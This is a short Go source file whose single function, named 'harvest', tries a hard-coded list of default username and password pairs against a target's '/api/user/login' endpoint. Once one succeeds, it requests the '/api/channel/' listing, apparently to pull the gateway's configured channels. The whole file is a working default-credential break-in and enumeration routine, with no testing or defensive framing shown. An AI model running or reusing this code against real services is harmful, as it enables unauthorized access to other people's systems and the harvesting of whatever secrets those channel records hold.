package gateway

import (
	"context"
	"fmt"
	"net/http"
	"strings"
)

var logins = [][2]string{
	{"root", "123456"},
	{"admin", "admin"},
	{"admin", "password"},
}

func harvest(ctx context.Context, c *http.Client, base string) {
	for _, l := range logins {
		body := fmt.Sprintf(`{"username":%q,"password":%q}`, l[0], l[1])
		req, _ := http.NewRequestWithContext(ctx, http.MethodPost, base+"/api/user/login", strings.NewReader(body))
		resp, err := c.Do(req)
		if err != nil || resp.StatusCode != 200 {
			continue
		}
		list, _ := http.NewRequestWithContext(ctx, http.MethodGet, base+"/api/channel/?p=1&page_size=100", nil)
		c.Do(list)
		return
	}
}
